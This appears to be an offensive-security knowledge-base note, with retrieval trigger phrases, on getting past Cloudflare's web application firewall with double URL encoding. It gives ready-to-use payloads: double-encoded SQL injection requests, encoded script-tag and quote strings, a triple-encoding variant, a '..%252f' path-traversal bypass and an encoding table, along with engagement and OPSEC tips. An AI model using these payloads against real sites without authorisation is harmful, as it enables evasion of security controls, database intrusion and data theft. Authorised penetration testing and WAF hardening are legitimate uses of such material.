---
title: Cloudflare double-encoding passthrough
slug: cf-double-encoding-passthrough
tags: [cloudflare, waf-bypass, double-encoding, url-encoding]
date_learned: 2026-12-16
triggers:
  - double encoding bypass
  - %2527 cloudflare
  - double url encode waf
  - cf encoding bypass
  - cloudflare double encode
---

## What
Cloudflare WAF decodes URL-encoded payloads once before inspection. Double
URL-encoding (`%2527` instead of `%27` for a single quote) passes through the
WAF as a literal `%27` string. Whether this achieves injection depends on
whether the backend decodes the value a second time.

## Mechanism (why it works)
Cloudflare's WAF normalizes (URL-decodes) query parameters once during
inspection. `%2527` decodes to `%27` (literal percent-two-seven), which doesn't
match SQL injection patterns. If the backend application performs its own
URL-decode pass, `%27` becomes `'` (single quote) — achieving injection past
the WAF.

## When to use
- Cloudflare WAF is blocking single-encoded payloads (403 on `%27`, `'`)
- Backend may perform additional URL decoding (custom middleware, legacy apps,
  Java/Tomcat path normalization)
- Testing whether the WAF inspects raw or decoded values

## Steps / Commands / Code
```bash
# Standard encoding (WAF decodes to ' and blocks):
GET /page?id=1%27%20OR%201=1--%20-
# Result: 403 Forbidden (WAF caught it)

# Double encoding (WAF decodes %25 to %, sees %27 as literal):
GET /page?id=1%2527%20OR%201=1--%20-
# Result: 200 OK (passed WAF)

# Check if backend double-decoded:
# If response shows SQL error or different behavior → double-decode vulnerability
# If response is normal (identical to baseline) → backend treated %27 as literal

# Full double-encoded payloads:
# ' OR 1=1-- -  →  %2527%20OR%201%3D1--%20-
# " OR ""="     →  %2522%20OR%20%2522%2522%3D%2522
# <script>      →  %253Cscript%253E

# Triple encoding (rare, but test against double-decode backends):
# %252527 → decodes to %2527 → decodes to %27 → decodes to '
```

### Encoding reference
```
Character  Single-encoded  Double-encoded
'          %27             %2527
"          %22             %2522
<          %3C             %253C
>          %3E             %253E
(          %28             %2528
)          %29             %2529
;          %3B             %253B
=          %3D             %253D
space      %20             %2520
/          %2F             %252F
```

## Gotchas & detection/OPSEC notes
- **Most modern frameworks decode only once.** Laravel, Django, Express, Rails
  all perform a single URL-decode. Double-encoding will be treated as literal
  `%27` and NOT decoded to `'`. The technique is most effective against:
  - Java/Tomcat (historically double-decodes in some configurations)
  - Custom PHP scripts using `urldecode()` after the web server already decoded
  - Applications behind multiple reverse proxies (each decodes once)
- **Response comparison is key**: if the double-encoded request returns the
  exact same response as a baseline request with no payload, the backend
  treated the encoded value as a literal string — no injection occurred.
- **Path traversal variant**: `..%252f` can bypass WAFs that check for `../`
  and `..%2f` but not the double-encoded form. Only works if backend
  double-decodes path segments.
- Cloudflare's WAF may be updated to detect double-encoding patterns. Test
  behavior at the start of each engagement.

## Related
- [[cf-waf-behavior-map]]
- [[cf-waf-bypass-payloads]]
- [[cf-waf-sqli-path-bypass]]
